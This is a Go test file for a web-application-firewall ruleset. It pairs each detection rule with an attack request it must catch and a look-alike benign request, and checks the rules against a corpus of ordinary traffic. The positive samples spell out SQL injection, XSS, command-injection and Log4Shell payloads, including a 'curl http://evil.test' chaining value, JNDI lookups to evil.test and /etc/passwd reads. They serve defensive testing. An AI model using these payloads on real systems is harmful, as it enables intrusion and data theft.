package managed

import (
	"encoding/json"
	"net/url"
	"strings"
	"testing"

	"github.com/Praximations/cloudflare/internal/edgeconfig"
	"github.com/Praximations/cloudflare/internal/policy"
)

// req is a sample request. Every field the managed rules read is known in
// its environment, so a rule evaluates to true or false, never unknown.
type req struct {
	method  string
	uri     string // path?query, as sent
	ua      string
	referer string
	cookie  string
	body    string
}

func (r req) env() policy.StaticEnv {
	method := r.method
	if method == "" {
		method = "GET"
	}
	path, query, _ := strings.Cut(r.uri, "?")
	env := policy.StaticEnv{
		"http.method":       policy.StringValue(method),
		"http.uri":          policy.StringValue(r.uri),
		"http.path":         policy.StringValue(path),
		"http.query":        policy.StringValue(query),
		"http.user_agent":   policy.StringValue(r.ua),
		"http.referer":      policy.StringValue(r.referer),
		"http.cookie":       policy.StringValue(r.cookie),
		"http.request.body": policy.StringValue(r.body),
	}
	args, _ := url.ParseQuery(query)
	for _, k := range []string{"cmd", "exec"} { // the argument names the rules read
		env[`http.request.args["`+k+`"]`] = policy.StringValue(args.Get(k))
	}
	return env
}

const browserUA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"

// samples holds, per rule, a request it must match and a similar benign
// request it must not.
var samples = map[string]struct{ pos, neg req }{
	"sqli-union-select":         {req{uri: "/item?id=1%20UNION%20ALL%20SELECT%20password%20FROM%20users"}, req{uri: "/news?q=labor+union+selects+leader"}},
	"sqli-tautology":            {req{uri: "/item?id=1%27%20OR%20%271%27%3D%271"}, req{uri: "/books?author=O%27Reilly+or+others"}},
	"sqli-time-based":           {req{uri: "/item?id=1+AND+SLEEP(5)"}, req{uri: "/blog?q=sleep+well"}},
	"sqli-stacked-queries":      {req{uri: "/item?id=1;%20DROP%20TABLE%20users"}, req{uri: "/shop?q=drop+table+tennis"}},
	"sqli-comment-evasion":      {req{uri: "/login?user=admin%27--"}, req{uri: "/q?text=it%27s+fine"}},
	"sqli-catalog-access":       {req{uri: "/q?x=select+*+from+information_schema.tables"}, req{uri: "/q?x=schema+information"}},
	"sqli-body":                 {req{method: "POST", uri: "/login", body: "user=a%27+or+1%3D1"}, req{method: "POST", uri: "/login", body: "user=alice&password=hunter2"}},
	"sqli-keyword-pair":         {req{uri: "/q?x=select+name+from+t"}, req{uri: "/q?x=a+selection+of+fromage"}},
	"xss-script-tag":            {req{uri: "/search?q=%3Cscript%3Ealert(1)%3C/script%3E"}, req{uri: "/blog/scripting-tips"}},
	"xss-javascript-uri":        {req{uri: "/go?u=javascript:alert(1)"}, req{uri: "/docs/javascript:the-good-parts"}},
	"xss-event-handler":         {req{uri: "/p?q=%3Cimg%20src=x%20onerror=alert(1)%3E"}, req{uri: "/products?sort=online"}},
	"xss-iframe":                {req{uri: "/p?q=%3Ciframe%20src=//evil.test%3E"}, req{uri: "/frames/gallery"}},
	"xss-svg-onload":            {req{uri: "/p?q=%3Csvg/onload=alert(1)%3E"}, req{uri: "/images/logo.svg"}},
	"xss-body":                  {req{method: "POST", uri: "/comment", body: "text=%3Cscript%3Ealert(1)%3C/script%3E"}, req{method: "POST", uri: "/comment", body: `{"comment":"great post"}`}},
	"traversal-dot-dot":         {req{uri: "/static/../../secret"}, req{uri: "/v1.2/docs/report..final.pdf"}},
	"traversal-double-encoding": {req{uri: "/a/%252e%252e/b"}, req{uri: "/deals/25%25off"}},
	"lfi-unix-files":            {req{uri: "/download?file=/etc/passwd"}, req{uri: "/blog/etc-tips"}},
	"lfi-windows-files":         {req{uri: "/dl?f=C:%5CWindows%5Csystem32%5Ccmd.exe"}, req{uri: "/windows/update-guide"}},
	"rce-command-substitution":  {req{uri: "/ping?ip=%24(whoami)"}, req{uri: "/cart?price=%2410"}},
	"rce-shell-chaining":        {req{uri: "/ping?host=127.0.0.1;curl%20http://evil.test"}, req{uri: "/music?q=rock%20%26%26%20roll"}},
	"rce-backticks":             {req{uri: "/q?x=%60id%60"}, req{uri: "/q?x=%60quoted%60"}},
	"rce-webshell-args":         {req{uri: "/shell.php?cmd=whoami"}, req{uri: "/run?cmd=build"}},
	"log4shell-jndi":            {req{uri: "/", ua: "${jndi:ldap://evil.test/a}"}, req{uri: "/", ua: browserUA}},
	"log4shell-obfuscated":      {req{uri: "/", ua: "${${::-j}ndi:ldap://evil.test/a}"}, req{uri: "/", ua: "price ${amount}"}},
	"sensitive-vcs":             {req{uri: "/.git/config"}, req{uri: "/github/readme"}},
	"sensitive-dotfiles":        {req{uri: "/.env"}, req{uri: "/environment"}},
	"sensitive-config-backup":   {req{uri: "/wp-config.php.bak"}, req{uri: "/wp-config.php"}},
	"sensitive-dumps":           {req{uri: "/backup/db.sql"}, req{uri: "/sql-tutorial"}},
	"scanner-user-agent":        {req{uri: "/", ua: "sqlmap/1.7.2#stable (https://sqlmap.org)"}, req{uri: "/", ua: browserUA}},
	"protocol-trace-method":     {req{method: "TRACE", uri: "/"}, req{method: "GET", uri: "/"}},
	"scanner-empty-user-agent":  {req{uri: "/", ua: ""}, req{uri: "/", ua: "curl/8.5.0"}},
}

// benign is a corpus of ordinary traffic no paranoia-1 rule may match.
var benign = []req{
	{uri: "/", ua: browserUA},
	{uri: "/index.html", ua: browserUA, referer: "https://www.google.com/"},
	{uri: "/favicon.ico", ua: browserUA},
	{uri: "/static/app.min.js?v=3.2.1", ua: browserUA},
	{uri: "/static/css/site.css", ua: browserUA},
	{uri: "/images/logo.svg", ua: browserUA},
	{uri: "/wp-content/uploads/2026/03/photo.jpg", ua: browserUA},
	{uri: "/api/v1/users?page=2&per_page=50&sort=name", ua: "okhttp/4.12.0"},
	{uri: "/api/v1/orders/12345", ua: "MyApp/2.3 (iPhone; iOS 18.1)"},
	{uri: "/search?q=select+a+plan", ua: browserUA},
	{uri: "/search?q=union+station+opening+hours", ua: browserUA},
	{uri: "/search?q=O%27Reilly+books+on+SQL", ua: browserUA},
	{uri: "/search?q=rock+%26+roll+hall+of+fame", ua: browserUA},
	{uri: "/search?q=how+to+sleep+better", ua: browserUA},
	{uri: "/search?q=drop+shipping+guide", ua: browserUA},
	{uri: "/search?q=%22exact+phrase%22+-minus", ua: browserUA},
	{uri: "/blog/2026/03/union-station-review", ua: browserUA},
	{uri: "/docs/javascript-guide", ua: browserUA},
	{uri: "/products/shoes?color=red&size=42", ua: browserUA, cookie: "session=abc123; theme=dark"},
	{uri: "/cart?coupon=SAVE10&total=%2499.90", ua: browserUA},
	{method: "POST", uri: "/login", ua: browserUA, body: "username=alice&password=correct+horse+battery"},
	{method: "POST", uri: "/api/v1/comments", ua: browserUA, body: `{"text":"I don't think so, but it's fine.","rating":5}`},
	{method: "POST", uri: "/graphql", ua: browserUA, body: `{"query":"{ user(id: 1) { name email } }"}`},
	{method: "PUT", uri: "/api/v1/profile", ua: browserUA, body: `{"bio":"Select your favourite from the list"}`},
	{method: "DELETE", uri: "/api/v1/sessions/current", ua: browserUA},
	{method: "OPTIONS", uri: "/api/v1/users", ua: browserUA},
	{method: "HEAD", uri: "/health", ua: "kube-probe/1.31"},
	{uri: "/robots.txt", ua: "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
	{uri: "/sitemap.xml", ua: "Mozilla/5.0 (compatible; bingbot/2.0)"},
	{uri: "/download?file=report-2026.pdf", ua: browserUA},
	{uri: "/redirect?to=https%3A%2F%2Fexample.com%2Fpath%3Fa%3D1", ua: browserUA},
	{uri: "/feed.xml", ua: "Feedly/1.0", referer: "https://feedly.com/"},
	{uri: "/calendar?from=2026-01-01&to=2026-12-31", ua: browserUA},
	{uri: "/math?expr=1%2B1%3D2", ua: browserUA},
	{uri: "/video/stream.m3u8", ua: "AppleCoreMedia/1.0.0"},
	{uri: "/api/v1/items?filter=name%20eq%20%27Widget%27", ua: "python-requests/2.32.3"},
}

func core(t *testing.T) edgeconfig.ManagedRuleset {
	t.Helper()
	rs, ok, err := Get(CoreID)
	if err != nil || !ok {
		t.Fatalf("Get(%s) = %v, %v", CoreID, ok, err)
	}
	return rs
}

func eval(t *testing.T, r edgeconfig.ManagedRule, q req) policy.Tri {
	t.Helper()
	prog, err := policy.Compile(r.Expression, policy.Options{})
	if err != nil {
		t.Fatalf("rule %s: %v", r.ID, err)
	}
	res, err := prog.EvalTri(q.env(), nil, nil)
	if err != nil {
		t.Fatalf("rule %s: %v", r.ID, err)
	}
	return res
}

func TestCoreLoads(t *testing.T) {
	rs := core(t)
	if rs.ID != CoreID || rs.Version != CoreVersion {
		t.Fatalf("got %s %s", rs.ID, rs.Version)
	}
	if n := len(rs.Rules); n < 25 || n > 64 {
		t.Errorf("%d rules; want about 25", n)
	}
	var progs []*policy.Program
	for _, r := range rs.Rules {
		prog, err := policy.Compile(r.Expression, policy.Options{})
		if err != nil {
			t.Fatalf("rule %s: %v", r.ID, err)
		}
		if prog.Cost() > policy.MaxRuleCost {
			t.Errorf("rule %s costs %d", r.ID, prog.Cost())
		}
		if len(prog.Lists()) != 0 {
			t.Errorf("rule %s references lists %v", r.ID, prog.Lists())
		}
		progs = append(progs, prog)
	}
	if _, err := policy.PhaseCost(progs...); err != nil {
		t.Error(err)
	}
	if err := Validate(rs); err != nil {
		t.Error(err)
	}
	all, err := Rulesets()
	if err != nil || len(all) != 1 || all[0].ID != CoreID {
		t.Fatalf("Rulesets() = %v, %v", all, err)
	}
	// Copies are deep.
	all[0].Rules[0].Tags[0] = "changed"
	if core(t).Rules[0].Tags[0] == "changed" {
		t.Error("Rulesets shares tag slices")
	}
	if _, ok, err := Get("nope"); ok || err != nil {
		t.Errorf("Get(nope) = %v, %v", ok, err)
	}
	if ok, _ := HasRule(CoreID, rs.Rules[0].ID); !ok {
		t.Error("HasRule misses a rule")
	}
	if ok, _ := HasRule(CoreID, "nope"); ok {
		t.Error("HasRule found an unknown rule")
	}
	if ok, _ := HasRule("nope", rs.Rules[0].ID); ok {
		t.Error("HasRule found a rule of an unknown ruleset")
	}
}

func TestRuleSamples(t *testing.T) {
	rs := core(t)
	for _, r := range rs.Rules {
		t.Run(r.ID, func(t *testing.T) {
			s, ok := samples[r.ID]
			if !ok {
				t.Fatalf("no positive/negative sample for rule %s", r.ID)
			}
			if got := eval(t, r, s.pos); got != policy.True {
				t.Errorf("positive sample %+v: %v, want true", s.pos, got)
			}
			if got := eval(t, r, s.neg); got != policy.False {
				t.Errorf("negative sample %+v: %v, want false", s.neg, got)
			}
		})
	}
	ids := map[string]bool{}
	for _, r := range rs.Rules {
		ids[r.ID] = true
	}
	for id := range samples {
		if !ids[id] {
			t.Errorf("sample for unknown rule %s", id)
		}
	}
}

func TestBenignCorpus(t *testing.T) {
	if len(benign) < 30 {
		t.Fatalf("benign corpus has %d requests; want at least 30", len(benign))
	}
	for _, r := range core(t).Rules {
		for _, q := range benign {
			got := eval(t, r, q)
			switch {
			case got == policy.Unknown:
				t.Errorf("rule %s on %+v: unknown (the sample env must know every field)", r.ID, q)
			case got == policy.True && r.Paranoia == 1:
				t.Errorf("paranoia-1 rule %s matches benign request %s %s (ua %q, body %q)", r.ID, q.method, q.uri, q.ua, q.body)
			case got == policy.True:
				t.Logf("paranoia-%d rule %s matches benign request %s %s", r.Paranoia, r.ID, q.method, q.uri)
			}
		}
	}
}

func TestValidateRejects(t *testing.T) {
	good := core(t)
	tests := []struct {
		name   string
		mutate func(*edgeconfig.ManagedRuleset)
		want   string
	}{
		{"no id", func(rs *edgeconfig.ManagedRuleset) { rs.ID = "" }, "required"},
		{"no rules", func(rs *edgeconfig.ManagedRuleset) { rs.Rules = nil }, "no rules"},
		{"bad id", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].ID = "Bad ID" }, "invalid ID"},
		{"duplicate id", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[1].ID = rs.Rules[0].ID }, "duplicate"},
		{"no description", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].Description = "" }, "description"},
		{"bad action", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].Action = "challenge" }, "action"},
		{"bad paranoia", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].Paranoia = 5 }, "paranoia"},
		{"bad expression", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].Expression = "http.nope == 1" }, "unknown field"},
		{"list reference", func(rs *edgeconfig.ManagedRuleset) { rs.Rules[0].Expression = "ip.src in $bad" }, "rule"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			b, _ := json.Marshal(good)
			var rs edgeconfig.ManagedRuleset
			if err := json.Unmarshal(b, &rs); err != nil {
				t.Fatal(err)
			}
			tc.mutate(&rs)
			err := Validate(rs)
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("Validate = %v, want an error containing %q", err, tc.want)
			}
		})
	}
	if _, err := parse([]byte(`{"id":"x","version":"1","rules":[],"extra":1}`)); err == nil {
		t.Error("unknown fields must be rejected")
	}
}
